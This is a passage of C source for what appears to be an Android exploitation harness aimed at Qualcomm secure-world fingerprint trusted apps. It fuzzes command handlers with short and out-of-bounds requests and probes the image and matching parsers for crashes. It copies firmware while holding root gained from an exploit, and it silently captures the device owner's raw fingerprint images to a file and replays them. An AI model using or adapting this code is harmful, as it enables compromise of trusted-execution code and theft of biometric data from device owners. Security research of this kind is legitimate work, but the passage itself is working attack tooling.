    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (!base || blen < 0x1000) { QSEECom_shutdown_app(&h); return; }
    {
        uint8_t *rsp = base + 0x100;
        static const uint32_t cmds[] = { 42, 18, 44, 68, 35, 60, 0x6f };
        for (size_t i = 0; i < sizeof(cmds) / sizeof(cmds[0]); i++) {
            memset(base, 0, 0x40);
            ((uint32_t *)base)[0] = cmds[i];
            memset(rsp, 0, 0x900);
            rsp[0x800] = 0xff;
            errno = 0; send_alarmed = 0; alarm(8);
            int rc = QSEECom_send_cmd(h, base, 0x10, rsp, 0x900);
            alarm(0);
            uint32_t *rw = (uint32_t *)rsp;
            snprintf(ln, sizeof(ln),
                     "== gx cmd=%u rc=%d%s st=%08x inb=%02x w1=%08x w2=%08x\n",
                     cmds[i], rc, send_alarmed ? " ALARM" : "",
                     rw[0], rsp[0x800], rw[1], rw[2]);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            if (send_alarmed) break;
        }
    }
    QSEECom_shutdown_app(&h);
}

/* goodixfp length-gap campaign: short requests (4/5/8/0xc) to every
 * non-blacklisted command 1..110 plus cmd39 index 0..6. Host-only; the
 * dispatcher has no request-length validation and cmd39 lacks a lower
 * index bound. Gated by --gx-fuzz. */
static int gx_cmd_blacklisted(uint32_t c)
{
    switch (c) {
    case 1: case 2: case 3: case 5: case 6: case 7: case 12: case 19:
    case 21: case 23: case 24: case 25: case 34: case 36: case 39:
    case 41: case 43: case 45: case 46: case 49: case 54: case 55:
    case 56: case 57: case 61: case 63: case 88: case 102: case 103:
    case 104: case 105: case 106: case 107: case 109: case 110:
        return 1;
    default:
        return 0;
    }
}

static void gx_fuzz_probe(FILE *o)
{
    char ln[256];
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "goodixfp", 0x2000);
    snprintf(ln, sizeof(ln), "== gxf start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) return;
    uint8_t *base = *(uint8_t **)h;
    uint32_t blen = *(uint32_t *)((char *)h + 8);
    snprintf(ln, sizeof(ln), "== gxf buf=%p len=%u\n", (void *)base, blen);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (!base || blen < 0x1000) { QSEECom_shutdown_app(&h); return; }
    {
        uint8_t *rsp = base + 0x100;
        static const uint32_t lens[] = { 4, 5, 8, 0xc };
        int stop = 0;
        for (uint32_t cmd = 1; cmd <= 110 && !stop; cmd++) {
            if (gx_cmd_blacklisted(cmd)) continue;
            for (size_t li = 0; li < sizeof(lens) / sizeof(lens[0]) && !stop; li++) {
                memset(base, 0, 0x40);
                ((uint32_t *)base)[0] = cmd;
                memset(rsp, 0, 0x900);
                rsp[0x800] = 0xff;
                errno = 0; send_alarmed = 0; alarm(8);
                int rc = QSEECom_send_cmd(h, base, lens[li], rsp, 0x900);
                alarm(0);
                uint32_t *rw = (uint32_t *)rsp;
                snprintf(ln, sizeof(ln),
                         "== gxf cmd=%u len=%u rc=%d%s st=%08x inb=%02x\n",
                         cmd, lens[li], rc, send_alarmed ? " ALARM" : "",
                         rw[0], rsp[0x800]);
                fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
                if (send_alarmed || rc < 0) { stop = 1; }
            }
        }
        if (stop) {
            snprintf(ln, sizeof(ln), "== gxf STOP after a fault/timeout\n");
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        }
        /* cmd39 lower-bound test: index 0..6 */
        for (uint32_t idx = 0; idx <= 6; idx++) {
            memset(base, 0, 0x40);
            ((uint32_t *)base)[0] = 39;
            ((uint32_t *)base)[1] = idx;
            memset(rsp, 0, 0x900);
            rsp[0x800] = 0xff;
            errno = 0; send_alarmed = 0; alarm(8);
            int rc = QSEECom_send_cmd(h, base, 0x10, rsp, 0x900);
            alarm(0);
            uint32_t *rw = (uint32_t *)rsp;
            snprintf(ln, sizeof(ln), "== gxi idx=%u rc=%d%s st=%08x inb=%02x\n",
                     idx, rc, send_alarmed ? " ALARM" : "", rw[0], rsp[0x800]);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            if (send_alarmed || rc < 0) break;
        }
    }
    QSEECom_shutdown_app(&h);
}

/* goodixfp isolated test: cmd42 control, cmd39 index 0..6, liveness,
 * cmd51 with proper (0x45/0x50) and short (4) lengths, liveness after
 * each. rc<0 does not stop the sequence so a crashed session is
 * visible as failing liveness. Gated by --gx2. */
static void gx2_probe(FILE *o)
{
    char ln[256];
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "goodixfp", 0x2000);
    snprintf(ln, sizeof(ln), "== gx2 start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) return;
    uint8_t *base = *(uint8_t **)h;
    uint32_t blen = *(uint32_t *)((char *)h + 8);
    snprintf(ln, sizeof(ln), "== gx2 buf=%p len=%u\n", (void *)base, blen);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (!base || blen < 0x1000) { QSEECom_shutdown_app(&h); return; }
    {
        uint8_t *rsp = base + 0x100;
        struct { uint32_t cmd, p0, len; } steps[] = {
            { 42, 0, 0x10 },
            { 39, 0, 0x10 }, { 39, 1, 0x10 }, { 39, 2, 0x10 },
            { 39, 3, 0x10 }, { 39, 4, 0x10 }, { 39, 5, 0x10 },
            { 39, 6, 0x10 },
            { 42, 0, 0x10 },
            { 51, 0, 0x45 },
            { 42, 0, 0x10 },
            { 51, 0, 0x50 },
            { 42, 0, 0x10 },
            { 51, 0, 4 },
            { 42, 0, 0x10 },
        };
        for (size_t i = 0; i < sizeof(steps) / sizeof(steps[0]); i++) {
            uint32_t len = steps[i].len;
            if (len > blen) len = blen;
            memset(base, 0, 0x100);
            ((uint32_t *)base)[0] = steps[i].cmd;
            ((uint32_t *)base)[1] = steps[i].p0;
            memset(rsp, 0, 0x900);
            rsp[0x800] = 0xff;
            errno = 0; send_alarmed = 0; alarm(8);
            int rc = QSEECom_send_cmd(h, base, len, rsp, 0x900);
            alarm(0);
            uint32_t *rw = (uint32_t *)rsp;
            snprintf(ln, sizeof(ln),
                     "== gx2 cmd=%u p0=%u len=%u rc=%d%s st=%08x inb=%02x\n",
                     steps[i].cmd, steps[i].p0, len, rc,
                     send_alarmed ? " ALARM" : "", rw[0], rsp[0x800]);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            if (send_alarmed) break;
        }
    }
    QSEECom_shutdown_app(&h);
}

/* goodixfp cmd51 (0x33, HMAC token path) structured tests:
 *  1. len 0x55 all-zero: C==0 -> clean in-band -1 (no OOB).
 *  2. len 0x75 with D=0x20, F=0xc, C=0x20 and a dummy blob at req+0x55:
 *     in-bounds decapsulation attempt + HMAC; response carries the token.
 *  3. F=0x1000, C=0x100 (src OOB) as a crash probe, last.
 * liveness cmd42 after each step. Gated by --gx3. */
static void gx3_probe(FILE *o)
{
    char ln[256];
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "goodixfp", 0x2000);
    snprintf(ln, sizeof(ln), "== gx3 start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) return;
    uint8_t *base = *(uint8_t **)h;
    uint32_t blen = *(uint32_t *)((char *)h + 8);
    if (!base || blen < 0x1000) { QSEECom_shutdown_app(&h); return; }
    {
        uint8_t *rsp = base + 0x100;
        uint8_t *req = base;
        /* step 1: len 0x55 zeros */
        memset(req, 0, 0x100);
        req[0] = 0x33;
        memset(rsp, 0, 0x900); rsp[0x800] = 0xff;
        errno = 0; send_alarmed = 0; alarm(8);
        int rc = QSEECom_send_cmd(h, req, 0x55, rsp, 0x900);
        alarm(0);
        snprintf(ln, sizeof(ln), "== gx3 s1 len=55 rc=%d%s st=%08x inb=%02x\n",
                 rc, send_alarmed ? " ALARM" : "", ((uint32_t *)rsp)[0], rsp[0x800]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        /* liveness */
        memset(req, 0, 0x100); req[0] = 0x2a; /* cmd42 */
        memset(rsp, 0, 0x900); rsp[0x800] = 0xff;
        errno = 0; send_alarmed = 0; alarm(8);
        rc = QSEECom_send_cmd(h, req, 0x10, rsp, 0x900);
        alarm(0);
        snprintf(ln, sizeof(ln), "== gx3 live1 rc=%d%s st=%08x\n",
                 rc, send_alarmed ? " ALARM" : "", ((uint32_t *)rsp)[0]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        if (send_alarmed) goto out;
        /* step 2: len 0x75, D/F/C in-bounds + dummy blob */
        memset(req, 0, 0x100);
        req[0] = 0x33;
        *(uint32_t *)(req + 0x1d) = 0x20;   /* D nonzero */
        *(uint32_t *)(req + 0x4d) = 0x0c;   /* F offset */
        *(uint32_t *)(req + 0x51) = 0x20;   /* C length */
        memset(req + 0x55, 0x41, 0x20);     /* dummy blob at src */
        memset(rsp, 0, 0x900); rsp[0x800] = 0xff;
        errno = 0; send_alarmed = 0; alarm(8);
        rc = QSEECom_send_cmd(h, req, 0x75, rsp, 0x900);
        alarm(0);
        snprintf(ln, sizeof(ln),
                 "== gx3 s2 len=75 rc=%d%s st=%08x inb=%02x ts=%02x%02x%02x%02x h0=%02x%02x%02x%02x\n",
                 rc, send_alarmed ? " ALARM" : "", ((uint32_t *)rsp)[0], rsp[0x800],
                 rsp[0x1d], rsp[0x1e], rsp[0x1f], rsp[0x20],
                 rsp[0x25], rsp[0x26], rsp[0x27], rsp[0x28]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        /* liveness */
        memset(req, 0, 0x100); req[0] = 0x2a;
        memset(rsp, 0, 0x900); rsp[0x800] = 0xff;
        errno = 0; send_alarmed = 0; alarm(8);
        rc = QSEECom_send_cmd(h, req, 0x10, rsp, 0x900);
        alarm(0);
        snprintf(ln, sizeof(ln), "== gx3 live2 rc=%d%s st=%08x\n",
                 rc, send_alarmed ? " ALARM" : "", ((uint32_t *)rsp)[0]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        if (send_alarmed) goto out;
        /* step 3: OOB src F=0x1000, C=0x100 (crash probe) */
        memset(req, 0, 0x100);
        req[0] = 0x33;
        *(uint32_t *)(req + 0x1d) = 0x20;
        *(uint32_t *)(req + 0x4d) = 0x1000;
        *(uint32_t *)(req + 0x51) = 0x100;
        memset(rsp, 0, 0x900); rsp[0x800] = 0xff;
        errno = 0; send_alarmed = 0; alarm(8);
        rc = QSEECom_send_cmd(h, req, 0x55, rsp, 0x900);
        alarm(0);
        snprintf(ln, sizeof(ln), "== gx3 s3 oob rc=%d%s st=%08x inb=%02x\n",
                 rc, send_alarmed ? " ALARM" : "", ((uint32_t *)rsp)[0], rsp[0x800]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        memset(req, 0, 0x100); req[0] = 0x2a;
        memset(rsp, 0, 0x900); rsp[0x800] = 0xff;
        errno = 0; send_alarmed = 0; alarm(8);
        rc = QSEECom_send_cmd(h, req, 0x10, rsp, 0x900);
        alarm(0);
        snprintf(ln, sizeof(ln), "== gx3 live3 rc=%d%s st=%08x\n",
                 rc, send_alarmed ? " ALARM" : "", ((uint32_t *)rsp)[0]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    }
out:
    QSEECom_shutdown_app(&h);
}

/* goodixfp cmd51 state hypothesis: fresh TA -> cmd42 control, cmd1 INIT,
 * cmd18 status, liveness, cmd51 len 0x55, liveness. Gated by --gx4. */
static void gx4_probe(FILE *o)
{
    char ln[256];
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "goodixfp", 0x2000);
    snprintf(ln, sizeof(ln), "== gx4 start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) return;
    uint8_t *base = *(uint8_t **)h;
    uint32_t blen = *(uint32_t *)((char *)h + 8);
    if (!base || blen < 0x1000) { QSEECom_shutdown_app(&h); return; }
    {
        uint8_t *rsp = base + 0x100;
        uint8_t *req = base;
        struct { uint32_t cmd, len; } steps[] = {
            { 42, 0x10 }, { 1, 0x10 }, { 18, 0x10 }, { 42, 0x10 },
            { 51, 0x55 }, { 42, 0x10 },
        };
        for (size_t i = 0; i < sizeof(steps) / sizeof(steps[0]); i++) {
            memset(req, 0, 0x100);
            req[0] = (uint8_t)steps[i].cmd;
            if (steps[i].cmd == 51) {
                *(uint32_t *)(req + 0x1d) = 0x20;
                *(uint32_t *)(req + 0x4d) = 0x0c;
                *(uint32_t *)(req + 0x51) = 0x00;
            }
            memset(rsp, 0, 0x900); rsp[0x800] = 0xff;
            errno = 0; send_alarmed = 0; alarm(8);
            int rc = QSEECom_send_cmd(h, req, steps[i].len, rsp, 0x900);
            alarm(0);
            snprintf(ln, sizeof(ln), "== gx4 step=%u cmd=%u rc=%d%s st=%08x inb=%02x\n",
                     (unsigned)i, steps[i].cmd, rc, send_alarmed ? " ALARM" : "",
                     ((uint32_t *)rsp)[0], rsp[0x800]);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            if (send_alarmed) break;
        }
    }
    QSEECom_shutdown_app(&h);
}

/* fpctzapp image-parser fuzz: for each raster variant, a fresh TA
 * session with begin_enrol -> inject -> qualify -> enrol. Correct
 * modified-cmd/ION transport; watches for a genuine TA death (rc<0 or
 * alarm) and logs the last variant. RAM-only; no DB write. Gated by
 * --fpc-fuzzimg. */
static void fpc_fuzzimg_probe(FILE *o)
{
    char ln[256];
    int ion = open("/dev/ion", O_RDWR);
    if (ion < 0) {
        snprintf(ln, sizeof(ln), "== fimg ion errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); return;
    }
    struct ion_alloc_q ad;
    memset(&ad, 0, sizeof(ad));
    ad.len = 0x3000; ad.align = 0x1000; ad.heap_mask = 0x8000000;
    if (ioctl(ion, ION_IOC_ALLOC_, &ad) != 0) {
        snprintf(ln, sizeof(ln), "== fimg alloc errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(ion); return;
    }
    struct ion_fd_q fdq = { ad.handle, -1 };
    if (ioctl(ion, ION_IOC_MAP_, &fdq) != 0) {
        snprintf(ln, sizeof(ln), "== fimg map errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(ion); return;
    }
    uint8_t *buf = mmap(NULL, 0x3000, PROT_READ | PROT_WRITE, MAP_SHARED, fdq.fd, 0);
    if (buf == MAP_FAILED) {
        snprintf(ln, sizeof(ln), "== fimg mmap errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(fdq.fd); close(ion); return;
    }
    for (int v = 0; v < 120; v++) {
        struct QSEECom_handle *h = NULL;
        int sr = QSEECom_start_app(&h, "/firmware/image", "fpctzapp", 0x80);
        if (sr != 0 || !h) {
            snprintf(ln, sizeof(ln), "== fimg v=%d start=%d\n", v, sr);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            break;
        }
        uint8_t *base = *(uint8_t **)h;
        uint32_t blen = *(uint32_t *)((char *)h + 8);
        if (!base || blen < 0x80) { QSEECom_shutdown_app(&h); break; }
        uint8_t img[0x2a00];
        uint32_t seed = (0x9e3779b9u ^ ((uint32_t)getpid() * 2654435761u)) ^ (uint32_t)(v * 2246822519u);
        int period = 4 + (int)(seed % 21);
        int amp = 10 + (int)((seed >> 5) % 111);
        int orient = (int)((seed >> 9) & 3);
        int phase = (int)((seed >> 13) % (uint32_t)period);
        int pol = (int)((seed >> 17) & 1);
        for (uint32_t i = 0; i < 0x2a00; i++) {
            int x = (int)(i % 56), y = (int)(i / 56);
            int ph = (orient == 0) ? y : (orient == 1) ? x :
                     (orient == 2) ? (x + y) : (x + 2 * y);
            int d = (ph + phase) % period;
            int tri = (d < period / 2) ? d * 2 : (period - d) * 2;
            int val = 128 + (pol ? -1 : 1) * ((tri - period / 2) * amp * 2 / period);
            if (val < 0) val = 0; else if (val > 255) val = 255;
            img[i] = (uint8_t)val;
        }
        if (v % 17 == 0) memset(img, 0x00, 0x2a00);
        if (v % 19 == 0) memset(img, 0xff, 0x2a00);
        if (v % 23 == 0) {
            uint32_t s2 = seed | 1;
            for (uint32_t i = 0; i < 0x2a00; i++) {
                s2 = s2 * 1103515245u + 12345u;
                img[i] = (uint8_t)(s2 >> 16);
            }
        }
        int rb = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 0, 0, NULL, 0);
        uint32_t bst = ((uint32_t *)buf)[2];
        int ri = fpc_send_pkt(h, base, buf, fdq.fd, 6, 4, 0x2a00, img, 0x2a00);
        uint32_t ist = ((uint32_t *)buf)[2];
        int rq = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 4, 0, NULL, 0);
        uint32_t qst = ((uint32_t *)buf)[2];
        int re = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 1, 0, NULL, 0);
        uint32_t est = ((uint32_t *)buf)[2];
        uint32_t rem = ((uint32_t *)buf)[3];
        int was_alarm = send_alarmed;
        snprintf(ln, sizeof(ln),
                 "== fimg v=%d p=%d a=%d o=%d pol=%d beg=%d:%08x inj=%d:%08x q=%d:%08x e=%d:%08x rem=%08x\n",
                 v, period, amp, orient, pol, rb, bst, ri, ist, rq, qst, re, est, rem);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        QSEECom_shutdown_app(&h);
        if (rb < 0 || ri < 0 || rq < 0 || re < 0 || was_alarm) {
            snprintf(ln, sizeof(ln), "== fimg CRASH/STOP at v=%d\n", v);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            break;
        }
    }
    munmap(buf, 0x3000);
    close(fdq.fd);
    close(ion);
}

/* Copy the device's goodix/fpc TA images from /firmware/image to
 * /data/local/tmp/gxdev for host comparison with the firmware
 * artifacts. Needs root (the exploit window); SELinux is permissive at
 * that point. Gated by --cpfw. */
static void cpfw_probe(FILE *o)
{
    char ln[256];
    mkdir("/data/local/tmp/gxdev", 0777);
    DIR *d = opendir("/firmware/image");
    if (!d) {
        snprintf(ln, sizeof(ln), "== cpfw opendir errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); return;
    }
    struct dirent *e;
    while ((e = readdir(d)) != NULL) {
        if (strncmp(e->d_name, "goodix", 6) != 0 &&
            strncmp(e->d_name, "fpctz", 5) != 0 &&
            strncmp(e->d_name, "fpc", 3) != 0)
            continue;
        char src[256], dst[256];
        snprintf(src, sizeof(src), "/firmware/image/%s", e->d_name);
        snprintf(dst, sizeof(dst), "/data/local/tmp/gxdev/%s", e->d_name);
        int fd = open(src, O_RDONLY);
        if (fd < 0) {
            snprintf(ln, sizeof(ln), "== cpfw %s open errno=%d\n", e->d_name, errno);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); continue;
        }
        int od = open(dst, O_WRONLY | O_CREAT | O_TRUNC, 0644);
        if (od < 0) {
            close(fd);
            snprintf(ln, sizeof(ln), "== cpfw %s create errno=%d\n", e->d_name, errno);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); continue;
        }
        char b[65536];
        ssize_t n;
        long total = 0;
        while ((n = read(fd, b, sizeof(b))) > 0) {
            if (write(od, b, (size_t)n) != n) break;
            total += n;
        }
        close(fd);
        close(od);
        snprintf(ln, sizeof(ln), "== cpfw %s size=%ld\n", e->d_name, total);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    }
    closedir(d);
}

/* fpctzapp identify fuzz: inject a raster and run (0xb,3) identify
 * against the enrolled template. With a non-empty DB this reaches the
 * matching parser (0xd6a0/0xd72c). Logs statuses and the first packet
 * words; detects a genuine TA death. Gated by --fpc-identify. */
static void fpc_identify_probe(FILE *o)
{
    char ln[256];
    int ion = open("/dev/ion", O_RDWR);
    if (ion < 0) {
        snprintf(ln, sizeof(ln), "== fid ion errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); return;
    }
    struct ion_alloc_q ad;
    memset(&ad, 0, sizeof(ad));
    ad.len = 0x3000; ad.align = 0x1000; ad.heap_mask = 0x8000000;
    if (ioctl(ion, ION_IOC_ALLOC_, &ad) != 0) {
        snprintf(ln, sizeof(ln), "== fid alloc errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(ion); return;
    }
    struct ion_fd_q fdq = { ad.handle, -1 };
    if (ioctl(ion, ION_IOC_MAP_, &fdq) != 0) {
        snprintf(ln, sizeof(ln), "== fid map errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(ion); return;
    }
    uint8_t *buf = mmap(NULL, 0x3000, PROT_READ | PROT_WRITE, MAP_SHARED, fdq.fd, 0);
    if (buf == MAP_FAILED) {
        snprintf(ln, sizeof(ln), "== fid mmap errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(fdq.fd); close(ion); return;
    }
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "fpctzapp", 0x80);
    snprintf(ln, sizeof(ln), "== fid start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) goto out;
    {
        uint8_t *base = *(uint8_t **)h;
        uint32_t blen = *(uint32_t *)((char *)h + 8);
        if (!base || blen < 0x80) goto out;
        int r11 = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 11, 0, NULL, 0);
        snprintf(ln, sizeof(ln), "== fid dbid rc=%d st=%08x id=%08x %08x\n",
                 r11, ((uint32_t *)buf)[2], ((uint32_t *)buf)[4], ((uint32_t *)buf)[5]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        int r8 = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 8, 5, NULL, 0);
        snprintf(ln, sizeof(ln), "== fid count rc=%d st=%08x cnt=%08x id0=%08x\n",
                 r8, ((uint32_t *)buf)[2], ((uint32_t *)buf)[3], ((uint32_t *)buf)[4]);
        fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        for (int v = 0; v < 120; v++) {
            uint8_t img[0x2a00];
            uint32_t seed = (0x85ebca6bu ^ ((uint32_t)getpid() * 2654435761u)) ^ (uint32_t)(v * 2246822519u);
            int kind = (seed >> 4) % 10;
            fpc_mk_raster(kind, img);
            if (v % 7 == 0) {
                for (uint32_t i = 0; i < 0x2a00; i++)
                    img[i] = (uint8_t)((i * 31 + v * 17) & 0xff);
            }
            int ri = fpc_send_pkt(h, base, buf, fdq.fd, 6, 4, 0x2a00, img, 0x2a00);
            uint32_t ist = ((uint32_t *)buf)[2];
            int rd = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 3, 0, NULL, 0);
            uint32_t dst = ((uint32_t *)buf)[2];
            uint32_t d3 = ((uint32_t *)buf)[3];
            uint32_t d4 = ((uint32_t *)buf)[4];
            int was = send_alarmed;
            snprintf(ln, sizeof(ln),
                     "== fid v=%d kind=%d inj=%d:%08x id=%d:%08x w3=%08x w4=%08x\n",
                     v, kind, ri, ist, rd, dst, d3, d4);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            if (ri < 0 || rd < 0 || was) {
                snprintf(ln, sizeof(ln), "== fid CRASH/STOP at v=%d kind=%d\n", v, kind);
                fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
                break;
            }
        }
    }
out:
    if (h) QSEECom_shutdown_app(&h);
    munmap(buf, 0x3000);
    close(fdq.fd);
    close(ion);
}

/* fpctzapp real-image grab: poll (6,1) retrieve_raw until the TA image
 * object changes (a framework capture, i.e. the owner touching the
 * sensor), then re-inject the captured raster and run (0xb,3) identify
 * to exercise the match path. Gated by --fpc-realgrab. */
static void fpc_realgrab_probe(FILE *o)
{
    char ln[256];
    int ion = open("/dev/ion", O_RDWR);
    if (ion < 0) {
        snprintf(ln, sizeof(ln), "== fgrab ion errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); return;
    }
    struct ion_alloc_q ad;
    memset(&ad, 0, sizeof(ad));
    ad.len = 0x3000; ad.align = 0x1000; ad.heap_mask = 0x8000000;
    if (ioctl(ion, ION_IOC_ALLOC_, &ad) != 0) {
        snprintf(ln, sizeof(ln), "== fgrab alloc errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(ion); return;
    }
    struct ion_fd_q fdq = { ad.handle, -1 };
    if (ioctl(ion, ION_IOC_MAP_, &fdq) != 0) {
        snprintf(ln, sizeof(ln), "== fgrab map errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(ion); return;
    }
    uint8_t *buf = mmap(NULL, 0x3000, PROT_READ | PROT_WRITE, MAP_SHARED, fdq.fd, 0);
    if (buf == MAP_FAILED) {
        snprintf(ln, sizeof(ln), "== fgrab mmap errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); close(fdq.fd); close(ion); return;
    }
    struct QSEECom_handle *h = NULL;
    int sr = QSEECom_start_app(&h, "/firmware/image", "fpctzapp", 0x80);
    snprintf(ln, sizeof(ln), "== fgrab start rc=%d h=%p errno=%d\n", sr, (void *)h, errno);
    fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
    if (sr != 0 || !h) goto out;
    {
        uint8_t *base = *(uint8_t **)h;
        uint32_t blen = *(uint32_t *)((char *)h + 8);
        uint8_t cap[0x2a00];
        if (!base || blen < 0x80) goto out;
        uint32_t prev = 0;
        int grabbed = 0, ncap = 0;
        int maxit = g_fpc_realgrab_loop ? 2400 : 400;
        int caps_fd = -1;
        if (g_fpc_realgrab_loop) {
            char cp[64];
            snprintf(cp, sizeof(cp), "/data/local/tmp/fpc_caps_%d.bin", getpid());
            caps_fd = open(cp, O_WRONLY | O_CREAT | O_TRUNC, 0666);
        }
        for (int t = 0; t < maxit; t++) {
            int rr = fpc_send_pkt(h, base, buf, fdq.fd, 6, 1, 0x2a00, NULL, 0);
            uint32_t st = ((uint32_t *)buf)[2];
            uint8_t *img = buf + 0x10;
            uint32_t sum = 0, nz = 0;
            for (uint32_t i = 0; i < 0x2a00; i += 16) {
                sum = sum * 131 + img[i];
                if (img[i]) nz++;
            }
            int was = send_alarmed;
            if (t == 0 || sum != prev) {
                snprintf(ln, sizeof(ln),
                         "== fgrab t=%d rr=%d st=%08x sum=%08x nz=%u b=%02x%02x%02x%02x\n",
                         t, rr, st, sum, nz, img[0], img[1], img[2], img[3]);
                fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
            }
            if (t > 0 && sum != prev && nz > 0) {
                memcpy(cap, img, 0x2a00);
                grabbed = 1;
                ncap++;
                if (caps_fd >= 0) {
                    uint32_t hdr[4] = { 0x31435046u, (uint32_t)t, sum, nz };
                    (void)!write(caps_fd, hdr, sizeof(hdr));
                    (void)!write(caps_fd, cap, sizeof(cap));
                    fsync(caps_fd);
                }
                int ri = fpc_send_pkt(h, base, buf, fdq.fd, 6, 4, 0x2a00, cap, 0x2a00);
                uint32_t ist = ((uint32_t *)buf)[2];
                int rd = fpc_send_pkt(h, base, buf, fdq.fd, 0xb, 3, 0, NULL, 0);
                uint32_t dst = ((uint32_t *)buf)[2];
                uint32_t d3 = ((uint32_t *)buf)[3];
                uint32_t d4 = ((uint32_t *)buf)[4];
                snprintf(ln, sizeof(ln),
                         "== fgrab cap=%d t=%d reinj=%d:%08x identify=%d:%08x w3=%08x w4=%08x\n",
                         ncap, t, ri, ist, rd, dst, d3, d4);
                fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
                if (!g_fpc_realgrab_loop) break;
            }
            prev = sum;
            if (rr < 0 || was) break;
            usleep(250000);
        }
        if (!grabbed) {
            snprintf(ln, sizeof(ln), "== fgrab NO new capture\n");
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        } else if (g_fpc_realgrab_loop) {
            snprintf(ln, sizeof(ln), "== fgrab loop done caps=%d\n", ncap);
            fprintf(o, "%s", ln); net_line(ln); fflush(o); fsync(2);
        }
        if (caps_fd >= 0) close(caps_fd);
    }
out:
    if (h) QSEECom_shutdown_app(&h);
    munmap(buf, 0x3000);
    close(fdq.fd);
    close(ion);
}

/* fpctzapp identify fuzz seeded with a real captured raster. Reads
 * /data/local/tmp/fpc_seed.bin (exactly 0x2a00 bytes), applies one of
 * several mutations and runs inject (6,4) + identify (0xb,3) so the
 * matcher sees in-distribution ridge data. Gated by --fpc-seedimg. */
static void fpc_seedimg_probe(FILE *o)
{
    char ln[256];
    uint8_t seed[0x2a00];
    int sf = open("/data/local/tmp/fpc_seed.bin", O_RDONLY);
    if (sf < 0) {
        snprintf(ln, sizeof(ln), "== seedimg no seed errno=%d\n", errno);
        fprintf(o, "%s", ln); net_line(ln); return;
    }
    ssize_t got = read(sf, seed, sizeof(seed));
    close(sf);
    if (got != (ssize_t)sizeof(seed)) {
        snprintf(ln, sizeof(ln), "== seedimg short seed got=%ld\n", (long)got);
        fprintf(o, "%s", ln); net_line(ln); return;
    }
    int ion = open("/dev/ion", O_RDWR);
    if (ion < 0) return;
    struct ion_alloc_q ad;
    memset(&ad, 0, sizeof(ad));
    ad.len = 0x3000; ad.align = 0x1000; ad.heap_mask = 0x8000000;
    if (ioctl(ion, ION_IOC_ALLOC_, &ad) != 0) { close(ion); return; }
    struct ion_fd_q fdq = { ad.handle, -1 };
    if (ioctl(ion, ION_IOC_MAP_, &fdq) != 0) { close(ion); return; }
